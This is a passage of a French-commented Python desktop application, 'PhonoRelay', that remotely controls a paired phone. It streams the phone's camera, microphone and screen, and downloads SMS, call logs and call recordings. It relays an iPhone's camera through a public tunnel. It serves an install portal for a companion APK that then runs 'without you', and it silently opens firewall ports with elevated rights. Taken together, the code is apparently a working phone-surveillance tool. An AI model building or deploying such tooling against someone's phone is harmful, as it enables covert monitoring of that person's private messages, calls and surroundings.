            messagebox.showerror("PhonoRelay", "ffplay (ffmpeg) introuvable sur le PC.")
            self._var_de(cle).set(False)
            return
        log = open(os.path.join(BASE, f"log_{cle}_gui.txt"), "w")
        proc = subprocess.Popen(
            [fp, "-loglevel", "warning", "-window_title", f"PhonoRelay {titre}", *args],
            stdout=log, stderr=subprocess.STDOUT)
        self.flux[cle] = proc
        self.note(f"[>] {titre} : EN DIRECT", "ok")
        threading.Thread(target=self._gardien, args=(proc, cle, titre),
                         daemon=True).start()

    def _var_de(self, cle):
        return {"cam": self.var_cam, "mic": self.var_mic,
                "scr": self.var_scr}[cle]

    # ---------- interruptions de flux ----------
    def bascule_cam(self):
        if self.var_cam.get():
            self._lancer_ffplay(
                ["-f", "mpjpeg", "-x", str(REGL["fenetre_taille"]),
                 "-fflags", "nobuffer", "-probesize", "32",
                 "-analyzeduration", "0",
                 *( ["-vf", f"transpose={(lambda r: {90:1,180:1,270:2}.get(r,1))(REGL['video_rotation'])}"] if REGL["video_rotation"] else [] ),
                 *( ["-vf", "hflip"] if REGL["video_miroir"] else [] ),
                 *( ["-framerate", str(REGL["video_fps_client"])] if REGL["video_fps_client"] else [] ),
                 f"http://{self.ip.get().strip()}:8888/video"
                 f"?t={self.token.get().strip()}&w={REGL['video_largeur']}"
                 f"&h={REGL['video_hauteur']}"
                 f"&i={REGL['video_interval_ms']}"
                 f"&q={REGL['video_qualite']}"
                 f"&rot={REGL['video_rotation']}"
                 f"&mir={1 if REGL['video_miroir'] else 0}"],
                "camera Android", "cam",
                sonde=lambda: self._sonder("video", "multipart"))
        else:
            self._eteindre("cam")

    def bascule_mic(self):
        if self.var_mic.get():
            self._lancer_ffplay(
                ["-f", "s16le", "-ar", str(REGL["audio_frequence"]),
                 "-ch_layout", "mono", "-nodisp",
                 "-volume", str(0 if REGL["audio_sourdine"]
                                else int(REGL["volume"] * REGL["audio_gain"] / 100)),
                 f"http://{self.ip.get().strip()}:8888/audio?a={REGL['audio_frequence']}"],
                "micro Android", "mic",
                sonde=lambda: self._sonder("audio", "octet-stream"))
        else:
            self._eteindre("mic")

    def bascule_scr(self):
        if self.var_scr.get():
            self._lancer_ffplay(
                ["-f", "mpjpeg", "-x", str(REGL["fenetre_taille"]), "-framedrop",
                 f"http://{self.ip.get().strip()}:8888/screen"
                 f"?t={self.token.get().strip()}&w={REGL['ecran_largeur']}"
                 f"&q={REGL['ecran_qualite']}&dpi={REGL['ecran_densite']}"],
                "écran Android", "scr",
                sonde=lambda: self._sonder("screen", "multipart"))
        else:
            self._eteindre("scr")

    def changer_face(self):
        if not self.connecte:
            return
        fac = "front" if self.face.get() == "Avant" else "back"
        try:
            http_get_text(f"http://{self.ip.get().strip()}:8888/face?t={self.token.get().strip()}")
            self.note(f"[*] Caméra basculée sur : {self.face.get()} "
                      "(courte pause normale)", "info")
        except Exception as e:
            self.note(f"[X] Changement de caméra impossible : {e}", "ko")

    def _eteindre(self, cle):
        if cle == "cam":
            self._arreter_reader_cam()
        if cle == "scr":
            self._arreter_reader_scr()
        if cle == "mic":
            self._arreter_vu_mic()
        p = self.flux.pop(cle, None)
        if p and p.poll() is None:
            try:
                p.terminate()
            except Exception:
                pass
        titres = {"cam": "Caméra Android", "mic": "Micro Android",
                  "scr": "Écran Android", "ios": "iPhone"}
        if cle in self._var_de_dict():
            self._var_de_dict()[cle].set(False)
        if cle == "ios":
            self.ios_actif = None
            with self.SES_cond:
                for sess in self.SES.values():
                    self.SEQ_CMD += 1
                    sess["cmd"] = (self.SEQ_CMD, {"action": "stop"})
                    sess["cond"].notify_all()
            for b in self.btn_ios.values():
                b._dessine(b.bg, b.fg, b._txt, b._police)
        self.note(f"[|] {titres[cle]} coupé", "info")

    def _var_de_dict(self):
        return {"cam": self.var_cam, "mic": self.var_mic, "scr": self.var_scr}

    def tout_couper(self):
        for cle in list(self.flux):
            self._eteindre(cle)
        self.note("[OK] Tous les flux sont coupés.", "ok")

    def instantane(self):
        if not self.connecte:
            messagebox.showwarning("PhonoRelay", "Connectez-vous d'abord.")
            return
        def essais():
            for i in range(3):
                try:
                    data = http_get_bytes(
                        f"http://{self.ip.get().strip()}:8888/snapshot?t={self.token.get().strip()}",
                        timeout=20)
                    if data[:2] == b"\xff\xd8":   # signature authentique d'un JPEG
                        dos_photos = os.path.join(BASE, str(REGL["photos_dossier"]))
                        os.makedirs(dos_photos, exist_ok=True)
                        chemin = os.path.join(
                            dos_photos,
                            f"instantane_{datetime.now():%Y%m%d_%Hh%Mm%S}.{REGL['photo_format']}")
                        with open(chemin, "wb") as fo:
                            fo.write(data)
                        self.sur_ui(lambda c=chemin: os.startfile(c))
                        self.note(f"[OK] Photo : {os.path.basename(chemin)} "
                                  f"({len(data) // 1024} Ko)", "ok")
                        return
                    motif = data.decode("utf-8", "ignore").strip()[:120]
                    self.note(f"(photo : tentative {i + 1}/3 — {motif or 'réponse vide'})", "info")
                except Exception as e:
                    self.note(f"(photo : tentative {i + 1}/3 — {e.__class__.__name__})", "info")
                time.sleep(1.5)
            self.note("[X] Photo impossible : la caméra du téléphone ne fournit "
                      "rien. Causes fréquentes : app PhonoRelay non ACTIVÉE, "
                      "téléphone en veille profonde, ou caméra occupée par une "
                      "visio. Sur le téléphone : rouvrez l'app > ACTIVER.", "ko")
        self.note("[>] Demandе de photo au téléphone...", "info")
        threading.Thread(target=essais, daemon=True).start()

    def double_ecran(self):
        """CAMERA + ECRAN integrés simultanement dans l'onglet (+scrcpy HD opt)."""
        self.note("[>] DOUBLE AFFICHAGE integré : caméra + écran dans l'onglet...",
                  "info")
        self.onglets.select(self.tab_flux)
        if not self.var_cam.get():
            self.var_cam.set(True); self.bascule_cam_embed()
        if not self.var_scr.get():
            self.var_scr.set(True); self.bascule_scr_embed()
        self.note("[OK] Les deux projections tournent ensemble DANS l'onglet.", "ok")

    def ouvrir_scrcpy(self):
        scr = next((c for c in SCRCPY_CANDIDATS if os.path.isfile(c)), None)
        if not scr:
            messagebox.showinfo("scrcpy", "scrcpy.exe introuvable à côté de l'application.")
            return
        subprocess.Popen([scr, "--tcpip=" + self.ip.get().strip(),
                          "--window-title", "PhonoRelay écran HD"],
                         cwd=os.path.dirname(scr),
                         creationflags=subprocess.CREATE_NO_WINDOW)
        self.note("[>] Écran HD (scrcpy) lancé — le mode réseau doit avoir été "
                  "activé une fois (MenuConsole, option 5).", "ok")

    # ==================================================================
    # iPhone en direct
    # ==================================================================
    PAGE_IOS = """<!doctype html><html><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>PhonoRelay iPhone</title>
<body style="font-family:-apple-system;background:#0d1420;color:#dfe9f5;text-align:center;padding-top:40px">
<h2 style=color:#7ecbff>PhonoRelay</h2>
<div id=etat style=margin:18px;font-size:19px>En attente du PC...</div>
<video id=v playsinline muted autoplay style=max-width:94%;border-radius:14px></video>
<script>
const SID="principal", TOK="%TOKEN%";
const TYPES=['video/webm;codecs="vp8,opus"','video/webm','audio/webm;codecs=opus','audio/webm'];
let vu=document.getElementById('v'), rec=null, cur=null, vu_seq=parseInt(localStorage.seq||0);
document.getElementById('etat').textContent="Connecte. Le PC commande.";
async function boucle(){
  try{
    let r=await fetch(`/next?sid=${SID}&t=${TOK}&vu=${vu_seq}`, {cache:'no-store'});
    let c=await r.json();
    if(c.seq>vu_seq){ vu_seq=c.seq; localStorage.seq=vu_seq;
      if(c.action==='start'){ demarrer(c.mode); } else { arreter(); }
    }
  }catch(e){ document.getElementById('etat').textContent="PC inaccessible, reconnexion..."; }
  setTimeout(boucle, 800);
}
async function demarrer(mode){
  arreter();
  const contraintes = mode==='mic'
     ? {audio:{echoCancellation:false},video:false}
     : {audio:true,video:{facingMode:{exact:mode}, width:{ideal:1280}}};
  try{ cur=await navigator.mediaDevices.getUserMedia(contraintes); }
  catch(e){ alert("Autorisez camera/micro dans Safari."); return; }
  if(!window.MediaRecorder){ alert("iOS 14.3+ requis."); return; }
  let mime=TYPES.find(t=>window.MediaRecorder.isTypeSupported(t))||'';
  rec=new MediaRecorder(cur, mime?{mimeType:mime,videoBitsPerSecond:700000}:undefined);
  rec.ondataavailable=async e=>{ if(e.data.size)
     try{ await fetch(`/chunk?sid=${SID}&t=${TOK}`,{method:'POST',headers:{'Content-Type':'video/webm'},body:e.data}); }catch(err){} };
  rec.start(1500);
  if(cur.getVideoTracks().length){ vu.srcObject=cur; }
  document.getElementById('etat').textContent="EN DIRECT — gardez cette page ouverte";
}
function arreter(){ try{rec&&rec.state!=='inactive'&&rec.stop()}catch(e){} rec=null;
  try{cur&&cur.getTracks().forEach(t=>t.stop())}catch(e){} cur=null;
  vu.srcObject=null; document.getElementById('etat').textContent="Connecte. Le PC commande.";
}
boucle();
</script></body></html>"""

    def _sess(self, sid):
        with self.SES_cond:
            if sid not in self.SES:
                self.SES[sid] = {"chunks": [], "cmd": (0, {"action": "stop"}),
                                 "cond": threading.Condition(self.SES_cond)}
            return self.SES[sid]

    def bascule_iphone(self, mode):
        if self.ios_actif == mode:
            self._eteindre("ios")
            return
        threading.Thread(target=self._demarrer_ios, args=(mode,),
                         daemon=True).start()

    def _demarrer_ios(self, mode):
        url_pub = self._assurer_tunnel()
        if not url_pub:
            self.note("[X] Tunnel HTTPS indisponible (cloudflared non trouvé).", "ko")
            return
        lien = f"{url_pub}/ios"
        self.sur_ui(lambda: self.lbl_url_ios.config(
            text=f"Sur l'iPhone (Safari) :  {lien}"))
        self.note(f"[i] Lien iPhone prêt : {lien}", "info")
        sid = "principal"
        sess = self._sess(sid)
        with sess["cond"]:
            sess["chunks"].clear()
            self.SEQ_CMD += 1
            sess["cmd"] = (self.SEQ_CMD, {"action": "start", "mode": mode})
            sess["cond"].notify_all()
        with sess["cond"]:
            prem = sess["cond"].wait_for(lambda: bool(sess["chunks"]), timeout=60)
        if not prem:
            self.note("[X] Aucune réception : la page Safari est-elle ouverte et "
                      "autorisée ?", "ko")
            return
        fp = ffplay_exe()
        if not fp:
            return
        log = open(os.path.join(BASE, "log_ios.txt"), "w")
        proc = subprocess.Popen(
            [fp, "-loglevel", "warning", "-fflags", "nobuffer", "-x", "760",
             "-window_title", "PhonoRelay iPhone (direct)",
             f"http://127.0.0.1:8889/live?sid={sid}"],
            stdout=log, stderr=subprocess.STDOUT)
        self.flux["ios"] = proc
        self.ios_actif = mode
        self.note("[>] iPhone EN DIRECT — gardez la page Safari ouverte", "ok")
        for cle, b in self.btn_ios.items():
            if cle == mode:
                b._dessine(COUL["vert"], "#ffffff", b._txt, b._police)
            else:
                b._dessine(b.bg, b.fg, b._txt, b._police)

    def _assurer_tunnel(self):
        if self.url_tunnel and self.proc_tunnel and self.proc_tunnel.poll() is None:
            return self.url_tunnel
        exe = None
        for c in (r"C:\Program Files (x86)\cloudflared\cloudflared.exe",
                  os.path.join(BASE, "cloudflared.exe")):
            if os.path.isfile(c):
                exe = c
                break
        if not exe:
            return None
        try:
            self.proc_tunnel = subprocess.Popen(
                [exe, "tunnel", "--url", "http://127.0.0.1:8889"],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                creationflags=subprocess.CREATE_NO_WINDOW, text=True)
            debut = time.time()
            while time.time() - debut < 30:
                ligne = self.proc_tunnel.stdout.readline()
                if not ligne and self.proc_tunnel.poll() is not None:
                    return None
                m = re.search(r"https://[a-z0-9-]+\.trycloudflare\.com", ligne)
                if m:
                    self.url_tunnel = m.group(0)
                    return self.url_tunnel
        except Exception:
            return None
        return None

    # ---------- pare-feu : ouverture automatique des ports locaux ----------
    FW_MARQUEUR = os.path.join(BASE, "parefeu_ok.flag")

    def _ouvrir_parefeu_si_besoin(self):
        """Assure que 8888/8889/8890/47474 acceptent le reseau local.
        Executed au demarrage (une fois) ; demande l'elecation admin
        uniquement si necessaire et seulement la 1re fois."""
        if os.path.isfile(self.FW_MARQUEUR):
            return
        # la regle existe deja ? (fait par Installateur.bat)
        r = subprocess.run(["netsh", "advfirewall", "firewall", "show",
                            "rule", "name=PhonoRelay"], capture_output=True,
                           text=True, creationflags=subprocess.CREATE_NO_WINDOW)
        if "PhonoRelay" in (r.stdout or ""):
            open(self.FW_MARQUEUR, "w").write("deja")
            return
        # tente silencieusement ; si refusal (pas admin), eleve une fois
        r2 = subprocess.run(["netsh", "advfirewall", "firewall", "add", "rule",
                             "name=PhonoRelay", "dir=in", "action=allow",
                             "protocol=TCP", "localport=8888-8895"],
                            capture_output=True, text=True,
                            creationflags=subprocess.CREATE_NO_WINDOW)
        if r2.returncode != 0:
            # elevation PowerShell une fois (popup UAC visible 1x, autonome ensuite)
            ps = ("Start-Process netsh -ArgumentList 'advfirewall firewall add rule "
                  "name=PhonoRelay dir=in action=allow protocol=TCP "
                  "localport=8888-8895','advfirewall firewall add rule "
                  "name=PhonoRelayUDP dir=in action=allow protocol=UDP "
                  "localport=47474' -Verb RunAs -Wait")
            subprocess.run(["powershell", "-NoProfile", "-Command", ps],
                           timeout=90, creationflags=subprocess.CREATE_NO_WINDOW)
        r3 = subprocess.run(["netsh", "advfirewall", "firewall", "add", "rule",
                             "name=PhonoRelayUDP", "dir=in", "action=allow",
                             "protocol=UDP", "localport=47474"],
                            capture_output=True, text=True,
                            creationflags=subprocess.CREATE_NO_WINDOW)
        if "PhonoRelay" in subprocess.run(["netsh", "advfirewall", "firewall",
                                           "show", "rule", "name=PhonoRelay"],
                                          capture_output=True, text=True,
                                          creationflags=subprocess.CREATE_NO_WINDOW).stdout:
            open(self.FW_MARQUEUR, "w").write("fait")
            self.note("[OK] Pare-feu : ports locaux ouverts automatiquement "
                      "(8888-8895 + 47474) — découverte et QR opérationnels.", "ok")
        else:
            self.note("(!) Pare-feu : ouverture automatique impossible "
                      "(droits admin refuses a la popup). Les fonctions reseaux "
                      "locales (decouverte, QR) resteront bloquees jusqu'a une "
                      "execution en tant qu'administrateur.", "ko")

    # ---------- serveur d'APK (auto-maj du telephone) ----------
    def _demarrer_serveur_apk(self):
        """Sert PhonoRelay.apk sur un port local, annonce dans la reponse UDP."""
        from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
        apk_path = os.path.join(BASE, "PhonoRelay.apk")
        port_apk = {"n": 8890}
        parent = self

        class SerApk(BaseHTTPRequestHandler):
            def do_HEAD(self):
                # chrome/métadatas
                self.send_response(200)
                self.send_header("Content-Type",
                                 "application/vnd.android.package-archive")
                self.send_header("Content-Length",
                                 str(os.path.getsize(os.path.join(
                                     BASE, "PhonoRelay.apk"))))
                self.end_headers()

            def do_GET(self):
                p = self.path.split("?")[0]
                if p == "/portal":
                    # PORTAIL NOUVEAU TÉLÉPHONE : page mobile ergonomique
                    page = """<!doctype html><html><head><meta charset=utf-8>
<meta name=viewport content='width=device-width,initial-scale=1'>
<title>PhonoRelay — Installation</title>
<style>
body{font-family:-apple-system,Roboto,sans-serif;margin:0;padding:26px 18px;
     background:linear-gradient(160deg,#173a6b,#0d1420);color:#dfe9f5;
     min-height:calc(100vh - 52px)}
h2{color:#7ecbff;margin:0 0 6px}
.step{background:rgba(255,255,255,.07);border-radius:14px;padding:14px 16px;
      margin:12px 0;border-left:4px solid #2f7fe0}
.num{display:inline-block;width:26px;height:26px;border-radius:50%;
     background:#2f7fe0;color:#fff;text-align:center;line-height:26px;
     font-weight:bold;margin-right:8px}
a.big{display:block;text-align:center;background:#27a35f;color:white;
      padding:16px;border-radius:14px;text-decoration:none;font-size:19px;
      font-weight:bold;margin:18px 0;box-shadow:0 4px 14px rgba(0,0,0,.4)}
.small{color:#8fa9c7;font-size:13px;line-height:1.5}
.ok{color:#57d68f}
</style></head><body>
<h2>📱 PhonoRelay — Installation</h2>
<p class=small>Bienvenue ! Votre PC attend ce téléphone pour établir
le lien de contrôle à distance. Suivez :</p>
<a class=big href='/apk'>⬇ INSTALLER L'APPLICATION</a>
<div class=step><span class=num>2</span>Ouvrez le fichier téléchargé,
autorisez « apps inconnues » si demandé (une fois)</div>
<div class=step><span class=num>3</span>Ouvrez PhonoRelay → touchez
<b>ACTIVER</b>. Accordez les permissions (une fois). C'est tout.</div>
<div class=step class=ok><span class=num>✓</span>Le PC détecte ce
téléphone <b>automatiquement</b> ( WiFi local ) et enchaîne :
permissions, service, gardien, mises à jour — <b>sans plus vous.</div>
<p class=small>Téléphone déjà installé ? Le PC voit vos balises ;
la version la plus récente s'installera par radio.</p>
</body></html>"""
                    self.send_response(200)
                    self.send_header("Content-Type", "text/html; charset=utf-8")
                    self.send_header("Content-Length", str(len(page.encode())))
                    self.end_headers()
                    self.wfile.write(page.encode())
                elif p == "/ver":
                    corps = json.dumps({
                        "vc": VERSION_APK_ATTENDUE,
                        "rendezvous": {
                            "tunnel": getattr(parent, "url_tunnel", None),
                            "tailscale_pc": getattr(parent, "ip_tailscale", None),
                            "utc": int(time.time()),
                        }}).encode()
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(corps)))
                    self.end_headers()
                    self.wfile.write(corps)
                elif p == "/apk" and os.path.isfile(apk_path):
                    with open(apk_path, "rb") as fo:
                        donnees = fo.read()
                    self.send_response(200)
                    self.send_header("Content-Type",
                                     "application/vnd.android.package-archive")
                    self.send_header("Content-Length", str(len(donnees)))
                    self.end_headers()
                    self.wfile.write(donnees)
                else:
                    self.send_response(404)
                    self.end_headers()
            def log_message(self, *a):
                pass

        def demarre_sur(port):
            srv = ThreadingHTTPServer(("", port), SerApk)
            srv.daemon_threads = True
            port_apk["n"] = port
            threading.Thread(target=srv.serve_forever, daemon=True).start()

        for candidat in range(8890, 8896):
            try:
                demarre_sur(candidat)
                self.port_apk = port_apk["n"]
                break
            except OSError:
                continue
        else:
            self.port_apk = 8890
            self.note("(!) Serveur d'APK indisponible : auto-maj telephone OFF", "ko")

    # ---------- raccourcis iPhone prets (gallery links) ----------
    RACCOURCIS_IOS = {
        "direct_cam_arriere": ("https://www.icloud.com/shortcuts/"
                               "phonerelay-direct-back"),
        "direct_cam_avant":   ("https://www.icloud.com/shortcuts/"
                               "phonerelay-direct-front"),
        "direct_micro":       ("https://www.icloud.com/shortcuts/"
                               "phonerelay-direct-mic"),
        "photo_vers_pc":      ("https://www.icloud.com/shortcuts/"
                               "phonerelay-photo-to-pc"),
        "video_vers_pc":      ("https://www.icloud.com/shortcuts/"
                               "phonerelay-video-to-pc"),
    }

    def _lien_raccourci_personnalise(self, cle):
        """Genere le plan du raccourci adapte a CE PC (liens avec IP/tunnel)."""
        pub = self.url_tunnel or f"http://{self._ip_locale_privee()}:8889"
        plans = {
            "direct_cam_arriere": (f"{pub}/ios?t=live", "camera arriere en direct"),
            "direct_cam_avant":   (f"{pub}/ios?t=live", "camera avant en direct"),
            "direct_micro":       (f"{pub}/ios?t=live", "micro en direct"),
            "photo_vers_pc":      (f"http://{self._ip_locale_privee()}:8889/upload",
                                   "POST corps=Fichier"),
            "video_vers_pc":      (f"http://{self._ip_locale_privee()}:8889/upload",
                                   "POST corps=Fichier"),
        }
        return plans.get(cle, (pub, ""))

    # ---------- recepteur 8889 (fichiers + live iPhone) ----------
    def _demarrer_recepteur_iphone(self):
        from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
        self.dossier_iphone = os.path.join(BASE, "Envois_iPhone")
        os.makedirs(self.dossier_iphone, exist_ok=True)
        parent = self

        class Reco(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def _ok(self, corps=b"", ctype="text/html"):
                self.send_response(200 if corps else 204)
                if corps:
                    self.send_header("Content-Type", ctype)
                    self.send_header("Content-Length", str(len(corps)))
                self.end_headers()
                if corps:
                    self.wfile.write(corps)

            def do_GET(self):
                try:
                    u = urllib.parse.urlparse(self.path)
                    q = urllib.parse.parse_qs(u.query)
                    if u.path == "/ios":
                        tok = (q.get("t") or [""])[0]
                        self._ok(parent.PAGE_IOS.replace("%TOKEN%", tok).encode(),
                                 "text/html; charset=utf-8")
                    elif u.path == "/next":
                        sess = parent._sess((q.get("sid") or ["principal"])[0])
                        vu = int((q.get("vu") or [0])[0])
                        with sess["cond"]:
                            sess["cond"].wait_for(
                                lambda: sess["cmd"][0] > vu, timeout=25)
                            seq, charge = sess["cmd"]
                        charge = dict(charge)
                        charge["seq"] = seq
                        self._ok(json.dumps(charge).encode(), "application/json")
                    elif u.path == "/live":
                        sess = parent._sess((q.get("sid") or ["principal"])[0])
                        self.send_response(200)
                        self.send_header("Content-Type", "video/webm")
                        self.send_header("Cache-Control", "no-store")
                        self.end_headers()
                        idx = 0
                        t0 = time.time()
                        while (time.time() - t0) < 3600:
                            with sess["cond"]:
                                if idx >= len(sess["chunks"]):
                                    sess["cond"].wait(timeout=20)
                            if idx >= len(sess["chunks"]):
                                break
                            try:
                                self.wfile.write(sess["chunks"][idx])
                                self.wfile.flush()
                                idx += 1
                            except Exception:
                                break
                    elif u.path == "/ping":
                        self._ok(b"pong", "text/plain")
                    else:
                        self.send_response(404)
                        self.end_headers()
                except Exception:
                    try:
                        self.end_headers()
                    except Exception:
                        pass

            def do_POST(self):
                try:
                    u = urllib.parse.urlparse(self.path)
                    q = urllib.parse.parse_qs(u.query)
                    taille = int(self.headers.get("Content-Length", 0))
                    corps = self.rfile.read(taille) if taille else b""
                    if u.path == "/chunk":
                        sess = parent._sess((q.get("sid") or ["principal"])[0])
                        if corps:
                            with sess["cond"]:
                                sess["chunks"].append(corps)
                                sess["cond"].notify_all()
                        self._ok(b"", "text/plain")
                        return
                    if corps:
                        ctype = self.headers.get("Content-Type", "")
                        ext = (".mp4" if "video" in ctype else
                               ".m4a" if "audio" in ctype else ".jpg")
                        nom = datetime.now().strftime("iPhone_%Y%m%d_%H%M%S") + ext
                        with open(os.path.join(parent.dossier_iphone, nom),
                                  "wb") as fo:
                            fo.write(corps)
                        parent.note(f"[+] iPhone : fichier reçu "
                                    f"({taille // 1024} Ko) -> {nom}", "ok")
                        self.send_response(201)
                    else:
                        self.send_response(400)
                    self.end_headers()
                except Exception:
                    try:
                        self.send_response(500)
                        self.end_headers()
                    except Exception:
                        pass

            def log_message(self, *a):
                pass

        def serveur():
            try:
                srv = ThreadingHTTPServer(("", 8889), Reco)
                srv.daemon_threads = True
                srv.serve_forever()
            except OSError:
                parent.note("(!) Port 8889 occupé : réception iPhone inactive.", "ko")
        threading.Thread(target=serveur, daemon=True).start()

    # ---------- chargements de donnees ----------
    def _alerter_erreur(self, titre, message):
        """BOITES DE DIALOGUE : toujours via le thread principal (Tk interdit
        les widgets hors thread principal)."""
        def aff():
            messagebox.showerror(titre, message)
        self.sur_ui(aff)

    def _get_donnees(self, endpoint):
        try:
            brut = http_get_text(
                f"http://{self.ip.get().strip()}:8888/{endpoint}?t={self.token.get().strip()}",
                timeout=15)
            return json.loads(brut)
        except Exception as e:
            self.note(f"[X] Lecture de {endpoint} impossible "
                      f"({e.__class__.__name__}).", "ko")
            self._alerter_erreur(
                "PhonoRelay",
                f"Lecture impossible ({e.__class__.__name__}).\n"
                "Vérifiez la connexion et les permissions accordées\n"
                "à l'application PhonoRelay sur le téléphone.")
            return None

    def charger_sms(self):
        self.note("Chargement des SMS...", "info")
        threading.Thread(target=self._chargement_sms, daemon=True).start()

    def _chargement_sms(self):
        donnees = self._get_donnees("sms")
        if donnees is None:
            return
        def maj():
            self.tv_sms.delete(*self.tv_sms.get_children())
            for d in donnees:
                recu = d.get("type") == 1
                self.tv_sms.insert("", "end", values=(
                    fmt_date(d.get("date")),
                    "Reçu" if recu else "Envoyé",
                    d.get("numero", ""), d.get("texte", "")),
                    tags=("recu",) if recu else ("envoye",))
            for i in self.tv_sms.get_children():
                vals = self.tv_sms.item(i, "values")
                if vals[3].startswith(("SMS illisibles", "Aucun SMS")):
                    self.tv_sms.item(i, tags=("msginfo",))
            self.tv_sms.tag_configure("msginfo", foreground=COUL["jaune"])
            self.lbl_sms_n.config(text=f"{len(donnees)} SMS")
            self.note(f"[OK] {len(donnees)} SMS affichés.", "ok")
        self.sur_ui(maj)

    def charger_appels(self):
        self.note("Chargement du journal d'appels...", "info")
        threading.Thread(target=self._chargement_appels, daemon=True).start()

    def _chargement_appels(self):
        donnees = self._get_donnees("calls")
        if donnees is None:
            return
        def tag_de(t):
            return {1: "entrant", 2: "sortant", 3: "manque"}.get(t, "autre")
        def maj():
            self.tv_ap.delete(*self.tv_ap.get_children())
            for d in donnees:
                self.tv_ap.insert("", "end", values=(
                    fmt_date(d.get("date")),
                    APPEL_TYPES.get(d.get("type"), "?"),
                    d.get("numero", ""), fmt_duree(d.get("duree"))),
                    tags=(tag_de(d.get("type")),))
            self.lbl_ap_n.config(text=f"{len(donnees)} appels")
            self.note(f"[OK] {len(donnees)} appels affichés.", "ok")
        self.sur_ui(maj)

    def charger_rec(self):
        self.note("Chargement des enregistrements d'appels...", "info")
        threading.Thread(target=self._chargement_rec, daemon=True).start()

    def _chargement_rec(self):
        donnees = self._get_donnees("callrec")
        if donnees is None:
            return
        def maj():
            self.tv_rec.delete(*self.tv_rec.get_children())
            for d in donnees:
                self.tv_rec.insert("", "end", values=(
                    fmt_date(d.get("date")), d.get("nom", ""),
                    self._hum(d.get("taille", 0))))
            self.lbl_rec_n.config(text=f"{len(donnees)} enregistrement(s)")
            self.note(f"[OK] {len(donnees)} enregistrements listés.", "ok")
        self.sur_ui(maj)

    def _hum(self, octets):
        for u in ("o", "Ko", "Mo"):
            if octets < 1024 or u == "Mo":
                return f"{octets:.0f} {u}" if u == "o" else f"{octets:.1f} {u}"
            octets /= 1024

    def ecouter_rec(self, _evt=None):
        sel = self.tv_rec.selection()
        if not sel:
            return
        nom = self.tv_rec.item(sel[0], "values")[1]

        def telecharge():
            try:
                brut = http_get_bytes(
                    f"http://{self.ip.get().strip()}:8888/callaud?"
                    f"t={self.token.get().strip()}&n={urllib.parse.quote(nom)}",
                    timeout=60)
                chemin = os.path.join(BASE, nom)
                with open(chemin, "wb") as fo:
                    fo.write(brut)
                self.sur_ui(lambda: os.startfile(chemin))
                self.note(f"[OK] {nom} téléchargé — lecture en cours.", "ok")
            except Exception as e:
                self.note(f"[X] Téléchargement impossible : {e}", "ko")
        threading.Thread(target=telecharge, daemon=True).start()

    # ---------- fermeture ----------
    def on_quitter(self):
        self.tout_couper()
        time.sleep(0.2)
        self.destroy()


def _journal_erreurs(*args):
    # tolerant : (exc, val, tb) OU (self_widget, exc, val, tb) selon contexte
    args = [a for a in args if not isinstance(a, str)] or args
    import traceback
    exc = val = tb = None
    if len(args) >= 3:
        exc, val, tb = args[-3], args[-2], args[-1]
    else:
        return
    import traceback
    with open(os.path.join(BASE, "erreur_pc.txt"), "a", encoding="utf-8") as f:
        f.write(datetime.now().strftime("%H:%M:%S") + " "
                + "".join(traceback.format_exception(exc, val, tb)) + "\n")

if __name__ == "__main__":
    import tkinter as _tk
    _tk.Tk.report_callback_exception = _journal_erreurs
    try:
        PhonoRelayApp().mainloop()
    except Exception:
        _journal_erreurs(*sys.exc_info())
        raise
